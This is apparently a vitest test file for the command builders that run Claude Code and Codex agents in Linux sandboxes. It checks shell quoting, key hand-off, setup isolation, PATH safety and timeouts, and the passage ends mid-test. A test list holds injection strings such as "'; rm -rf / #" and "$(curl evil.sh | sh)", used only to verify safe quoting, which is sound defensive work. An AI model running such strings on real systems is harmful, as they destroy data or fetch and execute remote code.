import { execFileSync } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

import { describe, expect, it } from "vitest";

import {
    AGENT_KEY_PATH,
    APPROVED_SETUP_PATH,
    AGENT_KEY_STAGE_PATH,
    KEY_WANTED_MARK,
    PGREP_NONE_EXIT as PGREP_NONE,
    PGREP_SOME_EXIT as PGREP_SOME,
    REPO_DIR,
    SETUP_UNAPPROVED_PATH,
    buildKeyPublishCommand,
    agentEnv,
    buildAgentCommand,
    buildAgentPrompt,
    buildInstallCommand,
    buildPollCommand,
    buildPullRequestScript,
    buildRunScript,
    CODEX_LAST_MESSAGE_PATH,
    CODING_AGENTS,
    GIT_AUTH_PATH,
    KEY_WANTED_PATH,
    LEGACY_RUN_STATUS_PATH,
    RUN_DIR,
    RUN_LOG_PATH,
    parsePullRequestStatus,
    parseRunStatus,
    PROMPT_PATH,
    REPO_SETUP_FILE,
    RUN_STATUS_PATH,
    SETUP_LOG_PATH,
    SETUP_USER,
    buildCloneCommand,
    buildCommitCommand,
    buildDiffCommand,
    buildPushCommand,
    extraheaderKey,
    gitRemoteOf,
    isValidBranchName,
    parseRepoUrl,
    prBranchName,
    shellJoin,
    shellQuote,
} from "./commands";
import { createAzureDriver } from "../source-control/drivers/azure";
import { githubDriver } from "../source-control/drivers/github";
import { createGitlabDriver } from "../source-control/drivers/gitlab";

/**
 * These scripts run in Linux E2B sandboxes, so the cases that hand them to a real
 * bash skip on Windows, which has no `/bin/bash`. The string assertions still run there.
 */
const NO_BASH = process.platform === "win32";

/** The script runs in the Linux sandbox and calls GNU `stat -c` and `realpath -m`, which macOS has not. By platform, so CI never skips them. */
const NOT_LINUX = process.platform !== "linux";

const GITHUB_REMOTE = {
    cloneUrl: "https://github.com/a/b.git",
    credential: { basic: "eDp5", followRedirects: true, scope: "https://github.com", token: "xyz" },
};

/** What bash actually receives: run the command through `printf` and read back each argument. */
const bashArgv = (quotedArgs: string): string[] => {
    const output = execFileSync("/bin/bash", ["-c", String.raw`printf '%s\0' ${quotedArgs}`], { encoding: "utf8" });

    return output.split("\0").slice(0, -1);
};

const CODEX_PREFIX = /^'codex' /u;
const STDIN_SUFFIX = / < \S+$/u;
const PR_AUTH_SUBSHELL = /\( export GIT_CONFIG_COUNT=1 /gu;
const EXACT_VERSION = /^\d+\.\d+\.\d+$/u;
const SUBSHELL_EXPORT = /\( if \[ -s \S+ \]; then export GIT_CONFIG_COUNT=1/u;
const NUL_ERROR = /NUL/u;
const LOCK_REDIRECT = /9> (\S+)/u;
const SCRIPT_LOCK_REDIRECT = /9> (\S+key\.lock);/u;
const RESERVE_SECONDS = /setup_s=\$\(\(1080 - SECONDS - (\d+)\)\)/u;
const CHOWN_TIMEOUT = /timeout (\d+) sudo -n chown -R -h --from=neore-setup: "\$\(id -u\):\$\(id -g\)" \/home\/user\/repo/u;
const SCAN_TIMEOUT = /timeout (\d+) sudo -n pkill/u;
const CLEANUP_ROUNDS = /for _ in ((?:\d ?)+); do timeout/u;
const UNBOUNDED_PRIVILEGED = /(?<!timeout \d+ )sudo -n (?:chown|find|pkill)/u;
const WITHDRAW = /\( flock -w 10 9 \|\| echo [^)]*\) 9> \S+key\.lock/u;
const TIMED_COMMAND = /^(?:timeout|sleep) \d+$/u;
const COLLECTOR_LINE = /^(?:collect_setup_output\(\)|setup_snapshot\(\)|.*collector_ok=0;)/u;
const CASE_END = / ;;$/u;
const STOP_CALL = /setup_stop '[^']+'/gu;
const BRANCH_ERROR = /branch/u;
const PR_BRANCH = /^neore\/agent-[a-z0-9]{1,12}$/u;

const HOSTILE = [
    "it's",
    "'; rm -rf / #",
    "$(curl evil.sh | sh)",
    "`id`",
    ["$HOME $", "{PATH}"].join(""),
    String.raw`double " quote \ backslash`,
    "line\nbreak",
    "-rf",
    "--",
    "glob * ? [a]",
    "",
    "semi;colon && and || or | pipe > redirect < in",
    "unicode ✓ ünïcødé",
];

const QUOTED = /^'.*'$/u;

describe("shellQuote", () => {
    it.skipIf(NO_BASH).each(HOSTILE)("round-trips %j through bash unchanged", (value) => {
        expect(bashArgv(shellQuote(value))).toEqual([value]);
    });

    it.skipIf(NO_BASH)("keeps a joined argv as separate arguments", () => {
        expect(bashArgv(shellJoin(HOSTILE))).toEqual(HOSTILE);
    });

    it("refuses a NUL byte instead of truncating", () => {
        expect(() => shellQuote("a\0b")).toThrow(NUL_ERROR);
    });
});

describe("buildAgentCommand", () => {
    it("runs claude bare, non-interactive, bypassing prompts, prompt read from the file", () => {
        const command = buildAgentCommand("claude_code");

        expect(command).toBe(
            `claude --bare -p "$(cat ${PROMPT_PATH})" '--output-format' 'stream-json' '--verbose' '--permission-mode' 'bypassPermissions' '--no-session-persistence'`,
        );
    });

    it.skipIf(NO_BASH)("runs codex exec with no approvals or inner sandbox", () => {
        const argv = bashArgv(buildAgentCommand("codex").replace(CODEX_PREFIX, "").replace(STDIN_SUFFIX, ""));

        expect(argv).toEqual([
            "exec",
            "--dangerously-bypass-approvals-and-sandbox",
            "--skip-git-repo-check",
            "--ephemeral",
            "--ignore-user-config",
            "-C",
            "/home/user/repo",
            "-o",
            "/tmp/neore-agent-last-message.txt",
            "-",
        ]);
    });

    it("feeds codex the prompt on stdin", () => {
        expect(buildAgentCommand("codex").endsWith(`< ${PROMPT_PATH}`)).toBe(true);
    });

    it("never puts the prompt or a secret in the command line", () => {
        // The script's environment carries no key either: the key is a file the poller writes after repository setup.
        expect(agentEnv("claude_code")).not.toHaveProperty("ANTHROPIC_API_KEY");
        expect(agentEnv("codex")).not.toHaveProperty("CODEX_API_KEY");

        // The builders never receive a key, so none can appear.
        for (const agent of ["claude_code", "codex"] as const) {
            expect(buildAgentCommand(agent)).not.toContain("not-real");
            expect(buildRunScript({ agent, remote: GITHUB_REMOTE, timeoutSeconds: 600 })).not.toContain("not-real");
        }
    });

    it("names neore as Claude Code's entrypoint, and only for Claude Code", () => {
        expect(agentEnv("claude_code")["CLAUDE_CODE_ENTRYPOINT"]).toBe("neore");
        expect(agentEnv("codex")).not.toHaveProperty("CLAUDE_CODE_ENTRYPOINT");
        expect(buildAgentCommand("claude_code")).not.toContain("CLAUDE_CODE_ENTRYPOINT");
    });

    it("keeps the prompt from starting with a dash", () => {
        expect(buildAgentPrompt("-rf /").startsWith("-")).toBe(false);
    });
});

describe("buildInstallCommand", () => {
    it("installs the pinned version into the user prefix", () => {
        expect(buildInstallCommand("claude_code")).toContain(`'@anthropic-ai/claude-code@${CODING_AGENTS.claude_code.npmVersion}'`);
        expect(buildInstallCommand("codex")).toContain(`'@openai/codex@${CODING_AGENTS.codex.npmVersion}'`);
        expect(CODING_AGENTS.claude_code.npmVersion).toMatch(EXACT_VERSION);
        expect(CODING_AGENTS.codex.npmVersion).toMatch(EXACT_VERSION);
    });
});

describe("buildRunScript", () => {
    const script = buildRunScript({ agent: "claude_code", branch: "main", remote: GITHUB_REMOTE, timeoutSeconds: 1080 });

    it.skipIf(NO_BASH)("is valid bash", () => {
        expect(() => execFileSync("/bin/bash", ["-n"], { input: script })).not.toThrow();
    });

    const setupLine = script.split("\n").find((line) => line.includes(`timeout -k 10 "$setup_s" sudo -n -u ${SETUP_USER}`)) ?? "";

    it("clones, installs, runs the repository's setup, then runs the agent under what is left of the budget", () => {
        const clone = script.indexOf("git' 'clone'");
        const install = script.indexOf("npm ls -g");
        const setup = script.indexOf(setupLine);
        const keyWanted = script.indexOf(`touch ${KEY_WANTED_PATH}`);
        const agent = script.indexOf('timeout "$agent_s" claude --bare');

        expect(clone).toBeGreaterThan(0);
        expect(install).toBeGreaterThan(clone);
        expect(setupLine).not.toBe("");
        expect(setup).toBeGreaterThan(install);
        expect(keyWanted).toBeGreaterThan(setup);
        expect(agent).toBeGreaterThan(keyWanted);
        expect(script).toContain('agent_s=$((1080 - SECONDS)); [ "$agent_s" -lt 30 ] && finish agent:124');
        expect(script).toContain('finish "agent:$?"');
    });

    it("hands the GitHub credential to git only, and deletes it before setup and the agent", () => {
        const firstDelete = script.indexOf(`rm -f ${GIT_AUTH_PATH}`);

        expect(firstDelete).toBeGreaterThan(0);
        expect(firstDelete).toBeLessThan(script.indexOf(setupLine));
        // Exported inside the clone's subshell, never at the top level.
        expect(script).toMatch(SUBSHELL_EXPORT);
    });

    it("runs setup as its own user, in an empty environment with the neore hints, under its own timeout and log", () => {
        expect(setupLine).toContain(`timeout -k 10 "$setup_s" sudo -n -u ${SETUP_USER} -- env -i `);
        expect(setupLine).toContain("NEORE=1 NEORE_SETUP=fresh");
        expect(setupLine).toContain(">&8 2>&1 < /dev/null");
        // One interpreter whatever the file's mode or shebang says: neither is part of what an approval names.
        expect(setupLine).toContain(`exec bash ./${REPO_SETUP_FILE}`);
        expect(setupLine).not.toContain("[ -x");
        // No key, no credential, no inherited variable: `env -i` and nothing of the agent's.
        expect(setupLine).not.toContain("API_KEY");
        expect(setupLine).not.toContain("extraheader");
        expect(setupLine).not.toContain(AGENT_KEY_PATH);
        // `.git` is never handed over, so setup cannot plant hooks the agent's git would run, nor touch it while it is moved.
        expect(script).toContain(`sudo -n find /home/user/repo -path /home/user/repo/.git -prune -o -exec chown -h ${SETUP_USER}: {} +`);
        expect(script).not.toContain(`chown -R ${SETUP_USER}:`);
    });

    it("kills what setup left running, takes the repository back and checks .git before the key is requested", () => {
        const keyWanted = script.indexOf(`touch ${KEY_WANTED_PATH}`);
        const afterSetup = script.slice(script.indexOf(setupLine), keyWanted);

        expect(afterSetup).toContain(`sudo -n pkill -KILL -u ${SETUP_USER}`);
        // Only pgrep's own "nothing matched" (exit 1) clears the setup user; any other result stops the run.
        expect(afterSetup).toContain(`[ "$?" -eq 42 ] && { setup_gone=1; break; }`);
        expect(afterSetup).toContain(`[ "$setup_gone" -eq 1 ] || setup_stop 'could not confirm that its processes ended'`);
        // Only what the setup user owns is taken back, and a file owned by anyone else stops the run before the key.
        expect(afterSetup).toContain(
            `timeout 60 sudo -n chown -R -h --from=${SETUP_USER}: "$(id -u):$(id -g)" /home/user/repo || setup_stop 'could not take the working tree back'`,
        );
        // `find` must succeed and print nothing: its failure is not an empty tree.
        expect(afterSetup).toContain(
            `-not -uid "$(id -u)" -print -quit 2>&1); [ "$?" -eq 0 ] && [ -z "$foreign" ] || setup_stop 'a file in the working tree belongs to neither user, or could not be checked'`,
        );
        // Owning the working tree is enough to swap `.git` for one whose config runs a command.
        expect(afterSetup).toContain(
            '[ -n "$git_after" ] && [ "$git_after" = "$git_id" ] || setup_stop \'the .git directory changed or could not be checked\'',
        );
        // A file the agent writes later exists before setup, so setup cannot own it.
        expect(script.indexOf(`: > ${CODEX_LAST_MESSAGE_PATH}`)).toBeLessThan(script.indexOf(setupLine));
    });

    it("lets a failed or timed-out setup through to the agent, with a note, and skips setup without sudo", () => {
        const afterSetup = script.slice(script.indexOf(setupLine), script.indexOf('[ "$((1080 - SECONDS))"'));

        // The only way setup ends the run: the repository could not be taken back safely.
        expect(afterSetup.match(STOP_CALL)).toHaveLength(7);
        expect(afterSetup).not.toContain("finish ");
        expect(afterSetup).toContain("124 | 137)");
        expect(afterSetup).toContain(`>> ${PROMPT_PATH}`);
        expect(afterSetup).toContain("the agent starts anyway");
        expect(script).toContain("repository setup skipped");
    });

    it("gives the key to the agent's command alone, and deletes its file first", () => {
        const read = script.indexOf(`agent_key=$(cat ${AGENT_KEY_PATH}); rm -f ${AGENT_KEY_PATH}`);

        expect(read).toBeGreaterThan(script.indexOf(`touch ${KEY_WANTED_PATH}`));
        expect(script).toContain('ANTHROPIC_API_KEY="$agent_key" timeout "$agent_s" claude --bare');
        expect(script).not.toContain("export ANTHROPIC_API_KEY");
        expect(script).toContain("finish setup-failed:agent-key");
    });

    it("leaves repository setup out when asked, keeping the key hand-off", () => {
        const skipped = buildRunScript({ agent: "claude_code", remote: GITHUB_REMOTE, skipRepoSetup: true, timeoutSeconds: 1080 });

        expect(skipped).not.toContain(`sudo -n -u ${SETUP_USER}`);
        expect(skipped).not.toContain("setup-failed:repo-setup");
        expect(skipped).toContain(`repository setup (${REPO_SETUP_FILE}) skipped for this run`);
        expect(skipped).toContain(`touch ${KEY_WANTED_PATH}`);
        expect(buildRunScript({ agent: "claude_code", remote: GITHUB_REMOTE, skipRepoSetup: false, timeoutSeconds: 1080 })).toBe(
            buildRunScript({ agent: "claude_code", remote: GITHUB_REMOTE, timeoutSeconds: 1080 }),
        );
    });

    it.skipIf(NO_BASH)("writes the setup notes to the prompt with real newlines", () => {
        const noteLine = script.split("\n").find((line) => line.includes("printf") && line.includes(PROMPT_PATH)) ?? "";
        const output = execFileSync("/bin/bash", ["-c", `setup_exit=0; ${noteLine.trim().replace(`>> ${PROMPT_PATH}`, "").replace(CASE_END, "")}`], {
            encoding: "utf8",
        });

        expect(output).toBe(
            `\n\nThe repository's setup script (${REPO_SETUP_FILE}) ran before you started (exit code 0); its output is in ${SETUP_LOG_PATH}.\n`,
        );
    });

    it("only starts setup with a plain account of its own and the tools to end its processes", () => {
        const guard = script.split("\n").find((line) => line.includes("useradd")) ?? "";

        expect(guard).toContain("command -v pkill");
        expect(guard).toContain("command -v pgrep");
        expect(guard).toContain(`[ "$(id -u ${SETUP_USER})" -ne 0 ]`);
        expect(guard).toContain(`[ "$(id -u ${SETUP_USER})" != "$(id -u)" ]`);
        // The account may run nothing through sudo, not merely one command.
        expect(guard).toContain(`sudo -n -l -U ${SETUP_USER} 2>/dev/null | grep -q 'is not allowed to run sudo'`);
        // No supplementary groups; the private group is neither root's nor the runner's.
        expect(guard).toContain(`[ "$(id -G ${SETUP_USER})" = "$(id -g ${SETUP_USER})" ]`);
        expect(guard).toContain(`[ "$(id -g ${SETUP_USER})" -ne 0 ]`);
        expect(guard).toContain(`[ "$(id -g ${SETUP_USER})" != "$(id -g)" ]`);
        // The scanner must work before setup runs, and the first .git identity must exist.
        expect(script).toContain(`if [ -z "$git_id" ]; then skip_reason='the .git directory could not be read'`);
        // A process the account already has could change the tree while it is handed over.
        expect(script).toContain("a process of the setup account was already running");
        expect(guard).toContain('[ "$?" -eq 43 ]');
        expect(script).toContain(`elif [ "$setup_s" -lt 30 ]; then skip_reason='not enough time was left in the run'`);
    });

    it("bounds setup's output and time, and keeps its tail valid UTF-8", () => {
        expect(script).toContain(
            "{ : > /tmp/neore-setup.log; } 2>/dev/null && mkfifo -m 600 /home/user/.neore-run/setup.fifo && exec 8<>/home/user/.neore-run/setup.fifo 9</home/user/.neore-run/setup.fifo && { collect_setup_output <&9 9<&- 8>&- & collector=$!; exec 9<&-; } && collector_ok=1",
        );
        expect(script).toContain("skip_reason='its output log could not be set up'");
        expect(script).toContain('wait "$collector"');
        // Computed before the hand-over (a gate) and again after it, so the hand-over's own time is not setup's.
        expect(script.match(/setup_s=\$\(\(1080 - SECONDS - 380\)\)/gu)).toHaveLength(2);
        // After the hand-over, too little time left is a skip with its reason, not a failed script.
        expect(script.lastIndexOf("skip_reason='not enough time was left in the run'")).toBeGreaterThan(script.indexOf("chown -h neore-setup:"));
        expect(script).toContain('[ "$((1080 - SECONDS))" -lt 30 ] && finish agent:124');
        expect(script.indexOf('[ "$((1080 - SECONDS))" -lt 30 ]')).toBeLessThan(script.indexOf(`touch ${KEY_WANTED_PATH}`));
    });

    it("keeps the worst-case hand-back, with the key wait and the agent's minimum, inside the time reserved after setup", () => {
        const reserve = Number(script.match(RESERVE_SECONDS)?.[1]);
        const chown = Number(script.match(CHOWN_TIMEOUT)?.[1]);
        const scan = Number(script.match(SCAN_TIMEOUT)?.[1]);
        const rounds = (script.match(CLEANUP_ROUNDS)?.[1] ?? "").trim().split(" ").length;
        // Kill grace, rounds of kill + 1 s + scan, the collector's deadline, taking the working tree back and checking it.
        const handBack = 10 + rounds * (scan + 1 + scan) + 10 + chown + chown;

        expect(Number.isFinite(reserve + chown + scan + rounds)).toBe(true);
        expect(handBack + 60 + 30).toBeLessThanOrEqual(reserve);
        // Every command of the hand-back is bounded by one of those timeouts.
        const afterSetup = script.slice(script.indexOf("setup_gone=0"), script.indexOf('case "$setup_exit"'));

        expect(afterSetup).not.toMatch(UNBOUNDED_PRIVILEGED);
    });

    it.skipIf(NO_BASH)("runs the hand-back in the order it should, and its recorded timeouts and sleeps fit the reserve on the worst path", () => {
        const start = script.indexOf("    setup_gone=0");
        const end = script.indexOf("    git_after=$(stat");
        const section = script.slice(start, end);
        const reserve = Number(script.match(RESERVE_SECONDS)?.[1]);
        // Every external command is a stub that records what it was asked and how long it may take. The scanner reports
        // survivors four times and only then none (the worst path), and nothing is left running or foreign.
        const prelude = [
            "LOG=$(mktemp)",
            `trap 'command rm -f "$LOG"' EXIT`,
            "n=0",
            "collector=",
            "setup_snapshot() { :; }",
            `df() { echo header; case "$*" in *-Pi*) echo "fs 5000 1 4999 1% /";; *) echo "fs 1 1 999999 1% /";; esac; }`,
            `setup_stop() { echo "STOP: $1" >> "$LOG"; exit 9; }`,
            `timeout() { echo "timeout $1" >> "$LOG"; shift; "$@"; }`,
            `sleep() { echo "sleep $1" >> "$LOG"; }`,
            `rm() { :; }`,
            `find() { echo "find $*" >> "$LOG"; }`,
            `sudo() { echo "sudo $*" >> "$LOG"; case "$*" in *"bash -c"*) n=$((n+1)); [ "$n" -ge 5 ] && return ${String(PGREP_NONE)} || return ${String(PGREP_SOME)};; *) return 0;; esac; }`,
            "id() { echo 1000; }",
        ].join("\n");
        const ran = execFileSync("/bin/bash", ["-c", `${prelude}\n${section}\ncat "$LOG"`], { encoding: "utf8" })
            .trim()
            .split("\n");
        const scan = `sudo -n bash -c`;
        const round = ["timeout 10", `sudo -n pkill -KILL -u ${SETUP_USER}`, "sleep 1", "timeout 10", scan];
        const commands = ran.map((line) => (line.startsWith("sudo -n bash -c") ? scan : line));

        // The exact sequence: five rounds of kill, wait, scan; then the take-back and the check of what it left, each bounded.
        expect(commands).toEqual([
            ...round,
            ...round,
            ...round,
            ...round,
            ...round,
            "timeout 60",
            `sudo -n chown -R -h --from=${SETUP_USER}: 1000:1000 ${REPO_DIR}`,
            "timeout 60",
            `sudo -n find ${REPO_DIR} -not -uid 1000 -print -quit`,
            // The runner itself reads what it was handed back.
            "timeout 30",
            `find ${REPO_DIR} ( -type d ( ! -readable -o ! -executable ) -o -type f ! -readable ) -print -quit`,
        ]);

        const seconds = ran.reduce((total, line) => total + (TIMED_COMMAND.test(line) ? Number(line.split(" ", 2)[1]) : 0), 0);

        // Plus the kill grace and the collector's deadline, then the key wait and the agent's minimum.
        expect(seconds + 10 + 10 + 60 + 30).toBeLessThanOrEqual(reserve);
    });

    /** Runs the collector start-up line against `log` and a pipe in `directory`, then `after`. */
    const collect = (log: string, directory: string, after: string): string => {
        const lines = script.split("\n").filter((candidate) => COLLECTOR_LINE.test(candidate));
        const adapted = lines
            .map((line) => line.trim())
            .join("\n")
            .replaceAll("/tmp/neore-setup.log", () => shellQuote(log))
            .replaceAll("/home/user/.neore-run", () => shellQuote(directory));

        return execFileSync("/bin/bash", ["-c", `${adapted}; ${after}`], { encoding: "utf8", timeout: 10_000 });
    };

    it.skipIf(NO_BASH)("starts the log collector without ever blocking, and only reports it ready when it started", () => {
        const directory = mkdtempSync(join(tmpdir(), "neore-collector-"));

        try {
            // A writable log: output sent through fd 8 is kept, and the collector ends once fd 8 is closed.
            const log = join(directory, "setup.log");

            expect(
                collect(log, directory, `echo "ok=$collector_ok"; echo hello >&8; exec 8>&-; wait "$collector"; setup_snapshot; cat ${shellQuote(log)}`),
            ).toBe("ok=1\nhello\n");
            // A log that cannot be opened (a directory stands in for an unwritable file): no collector, no hang, not ready.
            expect(collect(directory, directory, 'echo "ok=$collector_ok collector=$collector"')).toBe("ok=0 collector=\n");
        } finally {
            rmSync(directory, { force: true, recursive: true });
        }
    });

    it.skipIf(NO_BASH)("has a readable snapshot of the setup output while a writer still holds the pipe open", () => {
        const directory = mkdtempSync(join(tmpdir(), "neore-snapshot-"));

        try {
            const log = join(directory, "setup.log");
            // The writer (fd 8) is never closed: nothing here reaches end-of-file. The loop waits, bounded, for the collector
            // to have taken the line, then reads what a stop would publish.
            const output = collect(
                log,
                directory,
                `echo "npm ERR! the build failed" >&8; for _ in $(seq 1 100); do [ -s ${shellQuote(join(directory, "setup-out.cur"))} ] && break; /bin/sleep 0.05; done; setup_snapshot; cat ${shellQuote(log)}; kill "$collector"`,
            );

            expect(output).toBe("npm ERR! the build failed\n");
        } finally {
            rmSync(directory, { force: true, recursive: true });
        }
    });

    const scriptLine = (needle: string): string => (script.split("\n").find((line) => line.includes(needle)) ?? "").trim();
    /** The script's clock is Bash's SECONDS, which keeps counting after it is set: a test reads a variable it controls instead. */
    const onClock = (line: string): string => line.replaceAll("SECONDS", "CLOCK");
    const bash = (code: string): string => execFileSync("/bin/bash", ["-c", code], { encoding: "utf8" }).trim();

    it.skipIf(NO_BASH)("stops before the key when the final ownership scan fails, even if it prints nothing", () => {
        const check = scriptLine("foreign=$(");
        const run = (sudo: string): string =>
            bash(`setup_stop() { echo STOPPED; }; timeout() { shift; "$@"; }; id() { echo 1000; }; sudo() { ${sudo}; }; ${check}; echo CONTINUED`);

        expect(run("return 0")).toBe("CONTINUED");
        // A scan that times out or fails prints nothing, which is not the same as a tree with nothing foreign in it.
        expect(run("return 1")).toContain("STOPPED");
        expect(run("return 124")).toContain("STOPPED");
        expect(run("echo /home/user/repo/hardlink")).toContain("STOPPED");
    });

    it.skipIf(NO_BASH)("claims the deadline fired only when the time setup was given has passed", () => {
        const check = scriptLine('case "$setup_exit" in 124 | 137)');
        const run = (exit: number, elapsed: number): string =>
            bash(
                `setup_exit=${String(exit)}; setup_deadline=0; setup_s=300; CLOCK=${String(1000 + elapsed)}; setup_t0=1000; ${onClock(check)}; echo $setup_deadline`,
            );

        // The script exited 124 by itself, or was killed, early: a failure, not a timeout.
        expect(run(124, 5)).toBe("0");
        expect(run(137, 60)).toBe("0");
        expect(run(124, 300)).toBe("1");
        expect(run(137, 299)).toBe("1");
        expect(run(1, 400)).toBe("0");
    });

    it.skipIf(NOT_LINUX)("refuses a PATH that runs commands from the checkout, from a relative entry, or from a directory setup can write", () => {
        const definition = scriptLine("path_unsafe()");
        const unsafe = (path: string, writable = false): string =>
            bash(`sudo() { return ${writable ? "42" : "43"}; }; ${definition}; PATH=${shellQuote(path)}; path_unsafe && echo unsafe || echo safe`);

        expect(unsafe("/usr/bin:/bin")).toBe("safe");
        expect(unsafe("/usr/bin:/home/user/repo/node_modules/.bin")).toBe("unsafe");
        expect(unsafe("/usr/bin:/home/user/repo/../repo/bin")).toBe("unsafe");
        expect(unsafe("/usr/bin:bin")).toBe("unsafe");
        expect(unsafe("/usr/bin", true)).toBe("unsafe");
        // /bin is a link on a merged-usr image: that alone is not unsafe.
        expect(unsafe("/bin")).toBe("safe");
    });

    it.skipIf(NOT_LINUX)("treats a write check that could not run as unsafe, whatever status it fails with", () => {
        const definition = scriptLine("path_unsafe()");
        const unsafe = (status: number): string =>
            bash(`sudo() { return ${String(status)}; }; ${definition}; PATH=/usr/bin:/bin; path_unsafe && echo unsafe || echo safe`);

        // Only the check's own "not writable" answer (43) passes: sudo refusing (1), a timeout (124), a missing binary (127) do not,
        // and neither does "writable" (42).
        expect(unsafe(43)).toBe("safe");

        for (const status of [0, 1, 2, 42, 124, 126, 127]) {
            expect(unsafe(status)).toBe("unsafe");
        }
    });

    it.skipIf(NOT_LINUX)("treats a path it could not resolve as unsafe, instead of probing an empty path that is never writable", () => {
        const definition = scriptLine("path_unsafe()");
        // Every probe would answer "not writable"; only the failed `realpath` can make the entry unsafe.
        const run = (resolver: string): string =>
            bash(`sudo() { return 43; }; ${resolver}; ${definition}; PATH=/usr/bin:/bin; path_unsafe && echo unsafe || echo safe`);

        expect(run("true")).toBe("safe");
        expect(run("realpath() { return 127; }")).toBe("unsafe");
        expect(run("realpath() { echo; }")).toBe("unsafe");
    });

    it.skipIf(NOT_LINUX)("looks through symlinks and up the parents of every PATH entry, for the typed path and the resolved one", () => {
        const root = mkdtempSync(join(tmpdir(), "neore-path-"));

        try {
            const definition = scriptLine("path_unsafe()");
            // `writable` is the one directory the setup account can write; everything else answers "not writable".
            const unsafe = (path: string, writable: string): string =>
                bash(
                    `sudo() { [ "$8" = ${shellQuote(writable)} ] && return 42; return 43; }; ${definition}; PATH=${shellQuote(`${path}:/usr/bin:/bin`)}; path_unsafe && echo unsafe || echo safe`,
                );

            bash(
                `cd ${shellQuote(root)} && mkdir -p wd/real/bin parent/bin safe/bin && ln -s wd/real/bin link-into-writable && ln -s ${shellQuote(join(root, "safe/bin"))} wd/link-out`,
            );

            // A symlink entry whose target lies in a writable directory.
            expect(unsafe(join(root, "link-into-writable"), join(root, "wd"))).toBe("unsafe");
            // A real entry whose parent can be written: setup could rename the entry.
            expect(unsafe(join(root, "parent/bin"), join(root, "parent"))).toBe("unsafe");
            // A link that lives in a writable directory and points somewhere safe: setup could retarget it.
            expect(unsafe(join(root, "wd/link-out"), join(root, "wd"))).toBe("unsafe");
            // And with nothing writable on the way, the same entries are fine.
            expect(unsafe(join(root, "link-into-writable"), "/nowhere")).toBe("safe");
            expect(unsafe(join(root, "parent/bin"), "/nowhere")).toBe("safe");
        } finally {
            rmSync(root, { force: true, recursive: true });
        }
    });

    /** Feeds `size` bytes of seeded data through the collector and returns [what went in, what the snapshot holds]. */
    const throughCollector = (size: number): [Buffer, Buffer] => {
        const directory = mkdtempSync(join(tmpdir(), "neore-exact-"));

        try {
            const input = Buffer.alloc(size);

            for (let index = 0; index < size; index += 1) {
                input[index] = (index * 31 + (index >> 8)) % 251;
            }

            writeFileSync(join(directory, "input"), input);

            const log = join(directory, "setup.log");

            collect(log, directory, `cat ${shellQuote(join(directory, "input"))} >&8; exec 8>&-; wait "$collector"; setup_snapshot`);

            return [input, readFileSync(log)];
        } finally {
            rmSync(directory, { force: true, recursive: true });
        }
    };

    it.skipIf(NOT_LINUX)("keeps every byte of output up to the cap, and exactly the newest cap once it is passed", () => {
        // Just below the cap, and across the points where the ring evicts a segment: nothing is lost early.
        for (const size of [1000, 917_504, 1_048_575, 1_048_576]) {
            const [input, kept] = throughCollector(size);

            expect(kept.equals(input)).toBe(true);
        }

        for (const size of [1_048_577, 1_300_000, 3_000_011]) {
            const [input, kept] = throughCollector(size);

            expect(kept).toHaveLength(1_048_576);
            expect(kept.equals(input.subarray(size - 1_048_576))).toBe(true);
        }
    });

    it.skipIf(NO_BASH)("starts the agent with its budget when 30 seconds are left, and records a timeout instead when 29 are", () => {
        const lines = script.split("\n");
        const from = lines.findIndex((line) => line.includes("agent_s=$(("));
        const to = lines.findIndex((line, index) => index > from && line.startsWith('finish "agent:'));
        const tail = onClock(lines.slice(from, to + 1).join("\n"));
        const run = (remaining: number): string =>
            bash(
                `finish() { echo "FINISH $1"; exit 0; }; timeout() { echo "AGENT timeout=$1"; return 0; }; agent_key=k; CLOCK=${String(1080 - remaining)}; ${tail}`,
            );

        // The generated tail, in its own order: the guard comes before the agent is started, and `finish` ends the script.
        expect(run(30)).toContain("AGENT timeout=30");
        expect(run(30)).toContain("FINISH agent:0");
        expect(run(29)).toBe("FINISH agent:124");
        expect(run(1)).toBe("FINISH agent:124");
    });

    it.skipIf(NOT_LINUX)("refuses an empty PATH component anywhere, and any pattern character, before looking at directories", () => {
        const definition = scriptLine("path_unsafe()");
        const unsafe = (path: string): string =>
            bash(`sudo() { return 43; }; ${definition}; PATH=${shellQuote(path)}; path_unsafe && echo unsafe || echo safe`);

        for (const path of ["/usr/bin:", ":/usr/bin", "/usr/bin::/bin", "", ":", "/usr/b*n:/bin", "/usr/bi?:/bin", "/usr/[b]in:/bin"]) {
            expect(unsafe(path)).toBe("unsafe");
        }

        expect(unsafe("/usr/bin:/bin")).toBe("safe");
    });

    it("takes its snapshot again when the collector rotated segments while it was read", () => {
        const snapshot = script.split("\n").find((line) => line.startsWith("setup_snapshot()")) ?? "";

        // The segment counter is read before and after the copy, and the copy is repeated (a bounded number of times) if it moved.
        expect(snapshot.match(/setup-out\.cur/gu)).toHaveLength(2);
        expect(snapshot).toContain('[ "$c" = "$d" ] && break');
        expect(snapshot).toContain('[ "$t" -lt 5 ]');
    });

    it.skipIf(NOT_LINUX)("keeps only the last bytes of a noisy setup's output", () => {
        const directory = mkdtempSync(join(tmpdir(), "neore-collector-"));

        try {
            const log = join(directory, "setup.log");
            const output = collect(
                log,
                directory,
                String.raw`head -c 3000000 /dev/zero | tr '\0' x >&8; echo end >&8; exec 8>&-; wait "$collector"; setup_snapshot; wc -c < ${shellQuote(log)}`,
            );

            expect(Number(output.trim())).toBeLessThanOrEqual(1_048_576);
            // The newest two segments: more than one, within the cap.
            expect(Number(output.trim())).toBeGreaterThan(458_752);
            // The last bytes are the ones kept: the end marker is there, and what came first is not.
            expect(readFileSync(log, "utf8").endsWith("xend\n")).toBe(true);
        } finally {
            rmSync(directory, { force: true, recursive: true });
        }
    });

    it("tells the log and the agent how long setup really got, and why it did not run", () => {
        expect(script).toContain('echo "repository setup hit its $setup_s-second limit; the agent starts anyway"');
        expect(script).toContain('"$setup_s" "$setup_exit"');
        expect(script).not.toContain("5-minute");
        expect(script).toContain('echo "repository setup skipped: $skip_reason"');
        expect(script).toContain("was not run (%s)");
    });

    it("holds disk space back while setup runs, and frees it before the control files are written", () => {
        const reserve = "/home/user/.neore-run/space-reserve";

        expect(script).toContain(`finish() { rm -f ${reserve}`);
        expect(script).toContain(`setup_stop() { rm -f ${reserve}`);
        expect(script).toContain("skip_reason='the sandbox has too little free disk space'");
        expect(script.indexOf(`fallocate -l 16M ${reserve}`)).toBeGreaterThan(0);
